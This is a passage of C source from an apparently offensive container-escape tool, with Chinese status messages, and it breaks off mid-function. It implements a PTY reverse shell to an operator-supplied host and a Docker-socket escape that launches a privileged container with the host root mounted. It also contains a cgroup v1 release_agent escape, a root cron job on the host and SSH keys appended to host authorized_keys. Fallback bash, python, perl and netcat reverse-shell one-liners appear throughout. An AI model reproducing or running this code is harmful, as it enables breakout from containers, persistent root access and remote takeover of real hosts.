static int run_pty_proxy(int sock)
{
    int master = posix_openpt(O_RDWR | O_NOCTTY);
    if (master < 0) return -1;
    if (grantpt(master) < 0 || unlockpt(master) < 0) {
        close(master);
        return -1;
    }
    char *slave_name = ptsname(master);
    if (!slave_name) {
        close(master);
        return -1;
    }
    int slave = open(slave_name, O_RDWR | O_NOCTTY);
    if (slave < 0) {
        close(master);
        return -1;
    }
    struct winsize ws;
    memset(&ws, 0, sizeof(ws));
    ws.ws_row = 40;
    ws.ws_col = 120;
    (void)ioctl(master, TIOCSWINSZ, &ws);

    pid_t pid = fork();
    if (pid < 0) {
        close(master);
        close(slave);
        return -1;
    }
    if (pid == 0) {
        close(master);
        (void)setsid();
        (void)ioctl(slave, TIOCSCTTY, 0);
        dup2(slave, 0);
        dup2(slave, 1);
        dup2(slave, 2);
        if (slave > 2) close(slave);
        execl("/bin/sh", "sh", "-i", (char *)NULL);
        execl("/bin/bash", "bash", "-i", (char *)NULL);
        _exit(127);
    }
    close(slave);

    char buf[8192];
    for (;;) {
        fd_set rfds;
        FD_ZERO(&rfds);
        FD_SET(sock, &rfds);
        FD_SET(master, &rfds);
        int maxfd = sock > master ? sock : master;
        int n = select(maxfd + 1, &rfds, NULL, NULL, NULL);
        if (n < 0) {
            if (errno == EINTR) continue;
            break;
        }
        if (FD_ISSET(sock, &rfds)) {
            ssize_t r = read(sock, buf, sizeof(buf));
            if (r <= 0) break;
            if (write_all_fd(master, buf, (size_t)r) < 0) break;
        }
        if (FD_ISSET(master, &rfds)) {
            ssize_t r = read(master, buf, sizeof(buf));
            if (r <= 0) break;
            if (write_all_fd(sock, buf, (size_t)r) < 0) break;
        }
    }
    close(master);
    kill(pid, SIGHUP);
    reap_child(pid);
    return 0;
}

static int cmd_revshell(int argc, char **argv)
{
    int host_shell = 0;
    for (int i = 0; i < argc; i++) {
        if (strcmp(argv[i], "--lhost") == 0 && i + 1 < argc) g_lhost = argv[++i];
        else if (strcmp(argv[i], "--lport") == 0 && i + 1 < argc) g_lport = atoi(argv[++i]);
        else if (strcmp(argv[i], "--host-shell") == 0) host_shell = 1;
    }
    if (!g_lhost || g_lport <= 0 || g_lport > 65535) {
        say("[-] revshell: --lhost IP --lport PORT required\n");
        return 1;
    }
    int fd = -1;
    char hp[320];
    snprintf(hp, sizeof(hp), "%s:%d", g_lhost, g_lport);
    fd = connect_tcp(hp);
    if (fd < 0) {
        say("[-] revshell: connect %s:%d failed: %s\n", g_lhost, g_lport, strerror(errno));
        return 1;
    }
    if (host_shell && geteuid() == 0) {
        (void)try_setns_file("/proc/1/ns/mnt", CLONE_NEWNS);
        (void)try_setns_file("/proc/1/ns/ipc", CLONE_NEWIPC);
        (void)try_setns_file("/proc/1/ns/uts", CLONE_NEWUTS);
        (void)try_setns_file("/proc/1/ns/net", CLONE_NEWNET);
        if (chroot("/proc/1/root") < 0)
            (void)chroot("/host");
        (void)chdir("/");
    }
    signal(SIGPIPE, SIG_IGN);
    if (run_pty_proxy(fd) == 0)
        return 0;
    dup2(fd, 0);
    dup2(fd, 1);
    dup2(fd, 2);
    if (fd > 2) close(fd);
    setenv("TERM", "xterm-256color", 1);
    char *sh_argv[] = { "sh", "-i", NULL };
    execve("/bin/sh", sh_argv, environ);
    execve("/bin/bash", sh_argv, environ);
    say("[-] exec /bin/sh failed: %s\n", strerror(errno));
    return 1;
}

/* ------------------------------------------------------------------ */
/* docker socket escape                                                */
/* ------------------------------------------------------------------ */

static void detect_endpoint(const char *opt_socket, const char *opt_tcp,
                            char *out, size_t outsz)
{
    out[0] = '\0';
    if (opt_socket && *opt_socket) {
        snprintf(out, outsz, "unix:%s", opt_socket);
        return;
    }
    if (opt_tcp && *opt_tcp) {
        snprintf(out, outsz, "tcp:%s", opt_tcp);
        return;
    }
    const char *env = getenv("DOCKER_HOST");
    if (env && *env) {
        if (strncmp(env, "unix://", 7) == 0) {
            snprintf(out, outsz, "unix:%s", env + 7);
            return;
        }
        if (strncmp(env, "tcp://", 6) == 0) {
            snprintf(out, outsz, "tcp:%s", env + 6);
            return;
        }
    }
    const char *cands[] = {
        "/var/run/docker.sock", "/run/docker.sock", NULL
    };
    for (int i = 0; cands[i]; i++) {
        struct stat st;
        if (stat(cands[i], &st) == 0 && S_ISSOCK(st.st_mode)) {
            snprintf(out, outsz, "unix:%s", cands[i]);
            return;
        }
    }
}

static void build_fallback_script(char *out, size_t outsz)
{
    snprintf(out, outsz,
        "#!/bin/sh\n"
        "LHOST='%s'; LPORT='%d'\n"
        "if [ -x /bin/bash ]; then exec /bin/bash -c \"bash -i >& /dev/tcp/$LHOST/$LPORT 0>&1\"; fi\n"
        "if command -v python3 >/dev/null 2>&1; then exec python3 -c \"import socket,os,pty;s=socket.socket();s.connect(('$LHOST',$LPORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn('/bin/sh')\"; fi\n"
        "if command -v perl >/dev/null 2>&1; then exec perl -e 'use Socket;$i=\"$LHOST\";$p=$LPORT;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'; fi\n"
        "if command -v nc >/dev/null 2>&1; then rm -f /tmp/.ngw_f; mkfifo /tmp/.ngw_f; cat /tmp/.ngw_f | /bin/sh -i 2>&1 | nc $LHOST $LPORT > /tmp/.ngw_f; fi\n",
        g_lhost ? g_lhost : "127.0.0.1", g_lport);
}

static int start_docker_container(const char *endpoint, const char *lhost, int lport,
                                  const char *image_opt, int dry_run)
{
    char verpath[] = "/version";
    struct http_resp r;
    if (http_do(endpoint, "GET", verpath, NULL, &r) < 0) {
        say("[-] Docker API 不可达: %s\n", endpoint);
        return -1;
    }
    if (r.status != 200) {
        say("[-] Docker /version 返回 %d: %.200s\n", r.status, r.body ? r.body : "");
        http_free(&r);
        return -1;
    }
    char ver[128] = "?";
    json_get_string(r.body, "ApiVersion", ver, sizeof(ver));
    say("[*] Docker API 可达 (%s, ApiVersion=%s)\n", endpoint, ver);
    http_free(&r);

    char ids[16][160];
    int nids = 0;
    if (image_opt && *image_opt) {
        copy_str(ids[0], sizeof(ids[0]), image_opt);
        nids = 1;
    } else {
        if (http_do(endpoint, "GET", "/images/json", NULL, &r) < 0 || r.status != 200) {
            say("[-] GET /images/json 失败\n");
            if (r.body) http_free(&r);
            return -1;
        }
        nids = collect_image_ids(r.body, ids, 16);
        http_free(&r);
        if (nids == 0) {
            say("[-] 没有可用镜像，无法创建容器\n");
            return -1;
        }
    }

    char self_host[PATH_MAX] = "";
    int have_host_bind = 0;
    if (ensure_workdir(1) == 0) {
        char self_local[PATH_MAX];
        snprintf(self_local, sizeof(self_local), "%s/self", g_workdir);
        if (copy_self(self_local) == 0) {
            snprintf(self_host, sizeof(self_host), "%s/self", g_host_workdir);
            have_host_bind = 1;
        } else {
            say("[!] 复制自身到 workdir 失败，使用脚本回退方案\n");
        }
    } else {
        say("[!] 无法获取 overlay upperdir，使用脚本回退方案\n");
    }

    char name[128];
    snprintf(name, sizeof(name), "ngwnflag-%u-%ld", (unsigned)getpid(), (long)time(NULL));

    for (int i = 0; i < nids; i++) {
        char *esc_img = json_escape(ids[i]);
        char cmd_json[2048];
        if (have_host_bind) {
            char *esc_hw = json_escape(g_host_workdir);
            snprintf(cmd_json, sizeof(cmd_json),
                "\"/payload/self\",\"revshell\",\"--lhost\",\"%s\",\"--lport\",\"%d\",\"--host-shell\"",
                lhost, lport);
            /* will build full json below with esc_hw */
            free(esc_hw);
        } else {
            char script[1024];
            build_fallback_script(script, sizeof(script));
            char cmdline[1536];
            snprintf(cmdline, sizeof(cmdline),
                "cat > /host/tmp/.ngwnflag_rs.sh <<'NGWN_EOF'\n%s\nNGWN_EOF\n"
                "chmod 755 /host/tmp/.ngwnflag_rs.sh\n"
                "chroot /host /bin/sh /tmp/.ngwnflag_rs.sh\n", script);
            char *esc_cmd = json_escape(cmdline);
            snprintf(cmd_json, sizeof(cmd_json), "\"/bin/sh\",\"-c\",\"%s\"", esc_cmd);
            free(esc_cmd);
        }

        size_t jcap = 4096 + ((size_t)strlen(ids[i]) + strlen(lhost) + 8) * 2 +
                      (have_host_bind ? (strlen(g_host_workdir) + 64) * 2 : 0);
        char *json = malloc(jcap);
        if (!json) { free(esc_img); return -1; }
        if (have_host_bind) {
            char *esc_hw = json_escape(g_host_workdir);
            snprintf(json, jcap,
                "{\"Image\":\"%s\",\"Cmd\":[%s],"
                "\"HostConfig\":{\"Privileged\":true,"
                "\"Binds\":[\"/:/host\",\"%s:/payload:ro\"],"
                "\"PidMode\":\"host\",\"NetworkMode\":\"host\",\"AutoRemove\":true}}",
                esc_img, cmd_json, esc_hw);
            free(esc_hw);
        } else {
            snprintf(json, jcap,
                "{\"Image\":\"%s\",\"Cmd\":[%s],"
                "\"HostConfig\":{\"Privileged\":true,"
                "\"Binds\":[\"/:/host\"],"
                "\"PidMode\":\"host\",\"NetworkMode\":\"host\",\"AutoRemove\":true}}",
                esc_img, cmd_json);
        }
        free(esc_img);

        if (dry_run) {
            say("[dry-run] endpoint=%s\n", endpoint);
            say("[dry-run] POST /containers/create?name=%s\n%s\n", name, json);
            free(json);
            return 0;
        }

        char path[512];
        snprintf(path, sizeof(path), "/containers/create?name=%s", name);
        if (http_do(endpoint, "POST", path, json, &r) < 0) {
            say("[-] create 请求失败: %s\n", strerror(errno));
            free(json);
            return -1;
        }
        free(json);
        if (r.status != 201) {
            say("[!] 镜像 %s 创建失败 (HTTP %d): %.300s\n", ids[i], r.status,
                r.body ? r.body : "");
            http_free(&r);
            continue;
        }
        char cid[160] = "";
        json_get_string(r.body, "Id", cid, sizeof(cid));
        http_free(&r);
        if (!cid[0]) {
            say("[-] create 响应无 Id\n");
            continue;
        }
        char start_path[256];
        snprintf(start_path, sizeof(start_path), "/containers/%s/start", cid);
        if (http_do(endpoint, "POST", start_path, "", &r) < 0) {
            say("[-] start 请求失败: %s\n", strerror(errno));
            return -1;
        }
        if (r.status != 204 && r.status != 304) {
            say("[-] 启动容器失败 (HTTP %d): %.300s\n", r.status, r.body ? r.body : "");
            http_free(&r);
            continue;
        }
        http_free(&r);
        say("[+] 已在 Docker 中启动特权容器 %s (%s)\n", name, cid);
        say("[+] 容器以 host pid/net namespace + 宿主根挂载运行静态 revshell\n");
        say("[*] 回连地址: %s:%d —— 请在攻击机监听: python3 scripts/listen.py -p %d\n",
            lhost, lport, lport);
        return 0;
    }
    return -1;
}

static int cmd_docker(int argc, char **argv)
{
    const char *sock = NULL, *tcp = NULL, *image = NULL;
    const char *lhost = NULL;
    int lport = 4444, dry = 0;
    for (int i = 0; i < argc; i++) {
        if (strcmp(argv[i], "--socket") == 0 && i + 1 < argc) sock = argv[++i];
        else if (strcmp(argv[i], "--tcp") == 0 && i + 1 < argc) tcp = argv[++i];
        else if (strcmp(argv[i], "--image") == 0 && i + 1 < argc) image = argv[++i];
        else if (strcmp(argv[i], "--lhost") == 0 && i + 1 < argc) lhost = argv[++i];
        else if (strcmp(argv[i], "--lport") == 0 && i + 1 < argc) lport = atoi(argv[++i]);
        else if (strcmp(argv[i], "--dry-run") == 0) dry = 1;
    }
    if (!lhost || !*lhost) {
        say("[-] docker-sock: --lhost IP required\n");
        return 1;
    }
    g_lhost = lhost;
    g_lport = lport;
    char endpoint[512];
    detect_endpoint(sock, tcp, endpoint, sizeof(endpoint));
    if (!endpoint[0]) {
        say("[-] 未发现 Docker socket（可 --socket PATH 或 --tcp host:port）\n");
        return 1;
    }
    return start_docker_container(endpoint, lhost, lport, image, dry) == 0 ? 0 : 1;
}

/* ------------------------------------------------------------------ */
/* cgroup v1 release_agent escape                                      */
/* ------------------------------------------------------------------ */

static int write_str_file(const char *path, const char *s)
{
    int fd = open(path, O_WRONLY);
    if (fd < 0) return -1;
    int rc = write_all_fd(fd, s, strlen(s));
    close(fd);
    return rc;
}

static int cmd_cgroup(int argc, char **argv)
{
    const char *lhost = NULL;
    int lport = 4444, dry = 0;
    for (int i = 0; i < argc; i++) {
        if (strcmp(argv[i], "--lhost") == 0 && i + 1 < argc) lhost = argv[++i];
        else if (strcmp(argv[i], "--lport") == 0 && i + 1 < argc) lport = atoi(argv[++i]);
        else if (strcmp(argv[i], "--dry-run") == 0) dry = 1;
    }
    if (!lhost || !*lhost) {
        say("[-] cgroup: --lhost IP required\n");
        return 1;
    }
    g_lhost = lhost;
    g_lport = lport;

    if (geteuid() != 0) {
        say("[-] cgroup release_agent 需要 root（先试 lpe 或 root stage）\n");
        return 1;
    }
    if (ensure_workdir(1) < 0) {
        say("[-] 无法定位 rootfs workdir / overlay upperdir（需要 overlayfs）\n");
        return 1;
    }
    find_upperdir();
    if (!g_upperdir[0]) {
        say("[-] 未找到 overlay upperdir，release_agent 无法访问容器内脚本\n");
        return 1;
    }

    char self_local[PATH_MAX], script_local[PATH_MAX];
    snprintf(self_local, sizeof(self_local), "%s/self", g_workdir);
    snprintf(script_local, sizeof(script_local), "%s/cg.sh", g_workdir);
    if (copy_self(self_local) < 0) {
        say("[-] 复制自身失败\n");
        return 1;
    }
    char host_self[PATH_MAX], host_script[PATH_MAX];
    snprintf(host_self, sizeof(host_self), "%s/self", g_host_workdir);
    snprintf(host_script, sizeof(host_script), "%s/cg.sh", g_host_workdir);

    char script[PATH_MAX + 256];
    snprintf(script, sizeof(script),
        "#!/bin/sh\n"
        "exec \"%s\" revshell --lhost %s --lport %d\n",
        host_self, lhost, lport);
    if (write_file_mode(script_local, script, strlen(script), 0755) < 0) {
        say("[-] 写脚本失败\n");
        return 1;
    }

    if (dry) {
        say("[dry-run] host self   : %s\n", host_self);
        say("[dry-run] host script : %s\n", host_script);
        say("[dry-run] script content:\n%s\n", script);
        say("[dry-run] 将挂载 cgroup v1，写入 release_agent 并触发 notify_on_release\n");
        return 0;
    }

    char cgdir[256];
    snprintf(cgdir, sizeof(cgdir), "/tmp/.ngwnflag_cg_%u", (unsigned)getpid());
    if (mkdir(cgdir, 0755) < 0 && errno != EEXIST) {
        say("[-] mkdir %s: %s\n", cgdir, strerror(errno));
        return 1;
    }

    static const char *ctrls[] = {
        "rdma", "memory", "devices", "freezer", "cpuset", "net_cls",
        "perf_event", "blkio", "pids", "cpu", "net_prio", "hugetlb",
        "misc", NULL
    };
    int mounted = 0;
    char release_path[512] = "";
    for (int i = 0; ctrls[i]; i++) {
        if (mount("cgroup", cgdir, "cgroup", 0, ctrls[i]) == 0) {
            snprintf(release_path, sizeof(release_path), "%s/release_agent", cgdir);
            if (access(release_path, F_OK) == 0) {
                mounted = 1;
                say("[*] cgroup v1 已挂载 (controller=%s)\n", ctrls[i]);
                break;
            }
            umount2(cgdir, MNT_DETACH);
        }
    }
    if (!mounted) {
        /* Check existing /sys/fs/cgroup/<controller>/release_agent */
        for (int i = 0; ctrls[i]; i++) {
            char p[512];
            snprintf(p, sizeof(p), "/sys/fs/cgroup/%s/release_agent", ctrls[i]);
            if (access(p, F_OK) == 0) {
                snprintf(cgdir, sizeof(cgdir), "/sys/fs/cgroup/%s",
                         ctrls[i]);
                snprintf(release_path, sizeof(release_path), "%s/release_agent", cgdir);
                mounted = 1;
                say("[*] 使用已存在的 cgroup v1 挂载: %s\n", cgdir);
                break;
            }
        }
    }
    if (!mounted) {
        say("[-] 无法挂载 cgroup v1（内核可能仅启用 cgroup v2 或缺少 CAP_SYS_ADMIN）\n");
        (void)rmdir(cgdir);
        return 1;
    }

    char xdir[600], notif[700], procs[700], procs2[700];
    snprintf(xdir, sizeof(xdir), "%s/x", cgdir);
    snprintf(notif, sizeof(notif), "%s/notify_on_release", xdir);
    snprintf(procs, sizeof(procs), "%s/cgroup.procs", xdir);
    snprintf(procs2, sizeof(procs2), "%s/x/cgroup.procs", cgdir);
    (void)mkdir(xdir, 0755);
    if (write_str_file(notif, "1") < 0) {
        say("[-] 写 %s 失败: %s\n", notif, strerror(errno));
        if (strncmp(cgdir, "/tmp/", 5) == 0) umount2(cgdir, MNT_DETACH);
        return 1;
    }
    if (write_str_file(release_path, host_script) < 0) {
        say("[-] 写 %s 失败: %s\n", release_path, strerror(errno));
        if (strncmp(cgdir, "/tmp/", 5) == 0) umount2(cgdir, MNT_DETACH);
        return 1;
    }

    pid_t p = fork();
    if (p == 0) {
        char pids[32];
        snprintf(pids, sizeof(pids), "%d", (int)getpid());
        int fd = open(procs2, O_WRONLY);
        if (fd >= 0) {
            (void)write_all_fd(fd, pids, strlen(pids));
            close(fd);
        }
        usleep(100000);
        _exit(0);
    }
    if (p > 0) {
        int st;
        waitpid(p, &st, 0);
    }
    say("[+] release_agent 已设置并触发: %s\n", host_script);
    say("[*] 回连地址: %s:%d —— 请在攻击机监听: python3 scripts/listen.py -p %d\n",
        lhost, lport, lport);
    sleep(1);
    if (strncmp(cgdir, "/tmp/", 5) == 0) umount2(cgdir, MNT_DETACH);
    return 0;
}

/* ------------------------------------------------------------------ */
/* host bind mount / page-cache overwrite                              */
/* ------------------------------------------------------------------ */

static int write_regular_or_pcache(const char *path, const uint8_t *data, size_t len,
                                   off_t offset, int pad, int dry_run)
{
    struct stat st;
    if (stat(path, &st) < 0) {
        say("[-] stat %s: %s\n", path, strerror(errno));
        return -1;
    }
    if (!S_ISREG(st.st_mode)) {
        say("[-] %s 不是普通文件\n", path);
        return -1;
    }
    uint8_t *buf = NULL;
    size_t blen = len;
    if (pad && offset == 0 && (off_t)len < st.st_size) {
        blen = (size_t)st.st_size;
        buf = malloc(blen);
        if (!buf) return -1;
        memset(buf, '#', blen);
        memcpy(buf, data, len);
        if (blen >= len + 2) {
            buf[len] = '\n';
            buf[len + 1] = '#';
        }
        data = buf;
    }
    int rc = -1;
    int fd = open(path, O_WRONLY);
    if (fd >= 0) {
        if (dry_run) {
            say("[dry-run] 普通写 %s offset=%lld len=%zu (文件大小 %lld)\n",
                path, (long long)offset, blen, (long long)st.st_size);
            close(fd);
            free(buf);
            return 0;
        }
        ssize_t w = pwrite(fd, data, blen, offset);
        if (w == (ssize_t)blen) {
            say("[+] 已直接写入 %s (%zu 字节)\n", path, blen);
            rc = 0;
        } else {
            say("[-] 写 %s 失败: %s\n", path, strerror(errno));
        }
        close(fd);
        free(buf);
        return rc;
    }
    errno = 0;
    /* Fall back to page-cache write (works on read-only bind mounts) */
    if (offset + (off_t)blen > st.st_size) {
        say("[-] 页缓存写不能扩展文件: %s 大小 %lld, 需要写至 %lld\n",
            path, (long long)st.st_size, (long long)(offset + (off_t)blen));
        free(buf);
        return -1;
    }
    if (ensure_workdir(0) < 0) {
        say("[-] 无法创建工作目录\n");
        free(buf);
        return -1;
    }
    char tmp[PATH_MAX];
    snprintf(tmp, sizeof(tmp), "%s/payload.bin", g_workdir);
    if (write_file_mode(tmp, data, blen, 0600) < 0) {
        say("[-] 写临时 payload 失败\n");
        free(buf);
        return -1;
    }
    if (dry_run) {
        say("[dry-run] 页缓存写 %s offset=%lld len=%zu (pcx write)\n",
            path, (long long)offset, blen);
        free(buf);
        return 0;
    }
    char offstr[32];
    snprintf(offstr, sizeof(offstr), "%lld", (long long)offset);
    int r = pcx_run("write", "--file", path, "--offset", offstr,
                    "--data-file", tmp, NULL, NULL, NULL);
    free(buf);
    if (r != 0) {
        say("[-] pcx write 失败 (退出码 %d)\n", r);
        return -1;
    }
    say("[+] 已通过页缓存写覆盖 %s (offset=%lld, %zu 字节)\n",
        path, (long long)offset, blen);
    return 0;
}

static void make_revshell_oneliner(char *out, size_t outsz, const char *lhost, int lport)
{
    snprintf(out, outsz,
        "/bin/sh -c \"(command -v bash >/dev/null 2>&1 && bash -c 'bash -i >& /dev/tcp/%s/%d 0>&1') || "
        "(command -v python3 >/dev/null 2>&1 && python3 -c 'import socket,os,pty;s=socket.socket();s.connect((\\\"%s\\\",%d));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn(\\\"/bin/sh\\\")') || "
        "(command -v nc >/dev/null 2>&1 && rm -f /tmp/.ngw_f && mkfifo /tmp/.ngw_f && cat /tmp/.ngw_f | /bin/sh -i 2>&1 | nc %s %d > /tmp/.ngw_f)\"",
        lhost, lport, lhost, lport, lhost, lport);
}

static int try_install_cron_in_hostroot(const char *hr, const char *lhost, int lport,
                                         int dry_run)
{
    char crondir[PATH_MAX], cronfile[PATH_MAX], binary[PATH_MAX];
    snprintf(crondir, sizeof(crondir), "%s/etc/cron.d", hr);
    snprintf(cronfile, sizeof(cronfile), "%s/ngwnflag", crondir);
    snprintf(binary, sizeof(binary), "%s/tmp/.ngwnflag_rs", hr);
    struct stat st;
    if (stat(crondir, &st) < 0 || !S_ISDIR(st.st_mode)) return -1;
    if (dry_run) {
        say("[dry-run] 将通过 %s 写 host /tmp/.ngwnflag_rs 并创建 host /etc/cron.d/ngwnflag\n", hr);
        return 0;
    }
    if (copy_self(binary) < 0) {
        say("[-] 无法写 host /tmp/.ngwnflag_rs: %s\n", strerror(errno));
        return -1;
    }
    chmod(binary, 0755);
    char line[512];
    snprintf(line, sizeof(line),
        "* * * * * root /tmp/.ngwnflag_rs revshell --lhost %s --lport %d --host-shell\n",
        lhost, lport);
    if (write_file_mode(cronfile, line, strlen(line), 0644) < 0) {
        say("[-] 写 host cron 失败: %s\n", strerror(errno));
        return -1;
    }
    say("[+] 已写入宿主 cron: /etc/cron.d/ngwnflag -> 每分钟以 root 执行 /tmp/.ngwnflag_rs\n");
    say("[*] 回连地址: %s:%d —— 监听: python3 scripts/listen.py -p %d\n",
        lhost, lport, lport);
    return 0;
}

static int cmd_host_mount(int argc, char **argv)
{
    const char *lhost = NULL, *sshkey = NULL;
    const char *overwrite = NULL, *payload_file = NULL;
    int lport = 4444, offset = 0, pad = 0, dry = 0;
    for (int i = 0; i < argc; i++) {
        if (strcmp(argv[i], "--lhost") == 0 && i + 1 < argc) lhost = argv[++i];
        else if (strcmp(argv[i], "--lport") == 0 && i + 1 < argc) lport = atoi(argv[++i]);
        else if (strcmp(argv[i], "--ssh-key") == 0 && i + 1 < argc) sshkey = argv[++i];
        else if (strcmp(argv[i], "--overwrite") == 0 && i + 1 < argc) overwrite = argv[++i];
        else if (strcmp(argv[i], "--payload-file") == 0 && i + 1 < argc) payload_file = argv[++i];
        else if (strcmp(argv[i], "--offset") == 0 && i + 1 < argc) offset = atoi(argv[++i]);
        else if (strcmp(argv[i], "--pad") == 0) pad = 1;
        else if (strcmp(argv[i], "--dry-run") == 0) dry = 1;
    }

    if (overwrite) {
        if (!payload_file) {
            say("[-] --overwrite 需要 --payload-file PATH\n");
            return 1;
        }
        size_t plen = 0;
        char *payload = slurp_file(payload_file, &plen);
        if (!payload) {
            say("[-] 读 payload 失败: %s\n", payload_file);
            return 1;
        }
        int rc = write_regular_or_pcache(overwrite, (const uint8_t *)payload, plen,
                                         offset, pad, dry);
        free(payload);
        return rc == 0 ? 0 : 1;
    }

    struct mntinfo mnts[256];
    int nm = parse_mountinfo(mnts, 256);
    char host_root[PATH_MAX] = "";
    say("%s[*] 宿主 bind 挂载分析%s\n", C_BOLD, C_RESET);
    for (int i = 0; i < nm; i++) {
        struct mntinfo *m = &mnts[i];
        if (pseudo_fstype(m->fstype)) continue;
        if (m->root[0] != '/') continue;
        if (strcmp(m->mp, "/") == 0) continue;
        if (strcmp(m->root, "/") == 0) {
            /* candidate host root: must actually expose /etc and /bin */
            char etcp[PATH_MAX], binp[PATH_MAX];
            snprintf(etcp, sizeof(etcp), "%s/etc", m->mp);
            snprintf(binp, sizeof(binp), "%s/bin", m->mp);
            if (file_exists(etcp) && file_exists(binp)) {
                if (!host_root[0])
                    copy_str(host_root, sizeof(host_root), m->mp);
                say("  [HOST-ROOT] %s (host / -> container %s)\n", m->mp,
                    is_ro_opts(m->opts) ? "ro" : "rw");
            } else {
                say("  [bind] host_root=/ -> %s (%s)\n", m->mp,
                    is_ro_opts(m->opts) ? "ro" : "rw");
            }
        } else if (sensitive_host_path(m->root)) {
            say("  [SENSITIVE] host_path=%s -> %s (%s)\n", m->root, m->mp,
                is_ro_opts(m->opts) ? "ro" : "rw");
        } else {
            say("  [bind] host_path=%s -> %s (%s)\n", m->root, m->mp,
                is_ro_opts(m->opts) ? "ro" : "rw");
        }
    }

    int any = 0;
    if (host_root[0] && lhost) {
        struct stat st;
        char crondir[PATH_MAX];
        snprintf(crondir, sizeof(crondir), "%s/etc/cron.d", host_root);
        if (stat(crondir, &st) == 0 && S_ISDIR(st.st_mode) &&
            access(crondir, W_OK) == 0) {
            if (try_install_cron_in_hostroot(host_root, lhost, lport, dry) == 0) {
                any = 1;
                if (!dry) mark_result(1);
            }
        } else {
            say("[!] 发现宿主根挂载 %s，但 /etc/cron.d 不可写（可配合 --overwrite + --pad 覆盖已有文件）\n",
                host_root);
        }
        if (sshkey && *sshkey) {
            size_t kl = 0;
            char *key = slurp_file(sshkey, &kl);
            if (key) {
                char sshdir[PATH_MAX], ak[PATH_MAX];
                snprintf(sshdir, sizeof(sshdir), "%s/root/.ssh", host_root);
                snprintf(ak, sizeof(ak), "%s/authorized_keys", sshdir);
                if (!dry) {
                    mkdir_p(sshdir, 0700);
                    int fd = open(ak, O_WRONLY | O_CREAT | O_APPEND, 0600);
                    if (fd >= 0) {
                        (void)write_all_fd(fd, key, kl);
                        if (kl == 0 || key[kl - 1] != '\n') (void)write_all_fd(fd, "\n", 1);
                        close(fd);
                        say("[+] 已追加 SSH 公钥到宿主 /root/.ssh/authorized_keys\n");
                        any = 1;
                        mark_result(1);
                    } else {
                        say("[-] 写 host authorized_keys 失败: %s\n", strerror(errno));
                    }
                } else {
                    say("[dry-run] 将追加 SSH 公钥到 %s\n", ak);
                    any = 1;
                }
                free(key);
            }
        }
    }

    /* Subdirectory bind mounts that map directly to useful host paths */
    for (int i = 0; i < nm; i++) {
        struct mntinfo *m = &mnts[i];
        if (pseudo_fstype(m->fstype)) continue;
        if (m->root[0] != '/' || strcmp(m->root, "/") == 0) continue;
        if (!sensitive_host_path(m->root)) continue;
        if (strstr(m->root, "/etc/cron.d") || strstr(m->root, "/var/spool/cron/crontabs")) {
            if (!lhost) continue;
            char oneliner[1024];
            make_revshell_oneliner(oneliner, sizeof(oneliner), lhost, lport);
            char file[PATH_MAX];
            if (strstr(m->root, "/etc/cron.d"))
                snprintf(file, sizeof(file), "%s/ngwnflag", m->mp);
            else
                snprintf(file, sizeof(file), "%s/root", m->mp);
            char line[1536];
            if (strstr(m->root, "/etc/cron.d"))
                snprintf(line, sizeof(line), "* * * * * root %s\n", oneliner);
            else
                snprintf(line, sizeof(line), "* * * * * %s\n", oneliner);
            if (dry) {
                say("[dry-run] 将写 cron 文件 %s\n%s", file, line);
                any = 1;
            } else {
                int fd = open(file, O_WRONLY | O_CREAT | O_APPEND, 0644);
                if (fd >= 0) {
                    (void)write_all_fd(fd, line, strlen(line));
                    close(fd);
                    say("[+] 已写入 cron 文件 %s（等待宿主机定时执行）\n", file);
                    any = 1;
                    mark_result(1);
                } else {
                    say("[-] 写 %s 失败: %s（可尝试 --overwrite 走页缓存写）\n",
                        file, strerror(errno));
                }
            }
        } else if (strstr(m->root, ".ssh") || strstr(m->root, "authorized_keys")) {
            if (!sshkey) {
                say("[*] 发现 SSH 目录挂载 %s -> %s，可传 --ssh-key 写入公钥\n",
                    m->root, m->mp);
                continue;
            }
            size_t kl = 0;
            char *key = slurp_file(sshkey, &kl);
            if (!key) continue;
            char ak[PATH_MAX];
            struct stat st;
            if (stat(m->mp, &st) == 0 && S_ISDIR(st.st_mode))
                snprintf(ak, sizeof(ak), "%s/authorized_keys", m->mp);
            else
                snprintf(ak, sizeof(ak), "%s", m->mp);
            if (dry) {
                say("[dry-run] 将追加 SSH 公钥到 %s\n", ak);
                any = 1;
            } else {
                int fd = open(ak, O_WRONLY | O_CREAT | O_APPEND, 0600);
                if (fd >= 0) {
                    (void)write_all_fd(fd, key, kl);
                    if (kl == 0 || key[kl - 1] != '\n') (void)write_all_fd(fd, "\n", 1);
                    close(fd);
                    say("[+] 已追加 SSH 公钥到 %s\n", ak);
                    any = 1;
                    mark_result(1);
                } else {
                    say("[-] 写 %s 失败: %s（可尝试 --overwrite 走页缓存写）\n",
                        ak, strerror(errno));
                }
            }
            free(key);
        } else if (strstr(m->root, "/etc/crontab") || strstr(m->root, "/etc/profile.d")) {
            say("[*] 敏感挂载 %s -> %s；可用 --overwrite <挂载内文件> --payload-file <脚本> --pad 覆盖\n",
                m->root, m->mp);
        }
    }

    if (!any)
        say("[*] 未自动命中可写宿主配置；可用 --overwrite 手动指定文件走页缓存写\n");
    return any ? 0 : 2;
}

/* ------------------------------------------------------------------ */
/* lpe / lateral / pcx passthrough                                     */
/* ------------------------------------------------------------------ */

static int cmd_lpe(int argc, char **argv)
{
    const char *target = NULL, *command = NULL;
    for (int i = 0; i < argc; i++) {
        if (strcmp(argv[i], "--target") == 0 && i + 1 < argc) target = argv[++i];
        else if (strcmp(argv[i], "--command") == 0 && i + 1 < argc) command = argv[++i];
    }
    const char *pcx = get_pcx_path();
    if (!pcx) {
        say("[-] 无法释放 pcx\n");
        return 1;
    }
    if (!command) {
        if (target) {
            const char *av[] = { pcx, "lpe", "--target", target, NULL };
            execv(pcx, (char *const *)av);
        } else {
            const char *av[] = { pcx, "lpe", NULL };
            execv(pcx, (char *const *)av);
        }
        say("[-] exec pcx 失败: %s\n", strerror(errno));
        return 1;
    }
    int pfd[2];
    if (pipe(pfd) < 0) return 1;
    pid_t p = fork();
    if (p < 0) return 1;
    if (p == 0) {
        close(pfd[1]);
        dup2(pfd[0], 0);
        close(pfd[0]);
        if (target) {
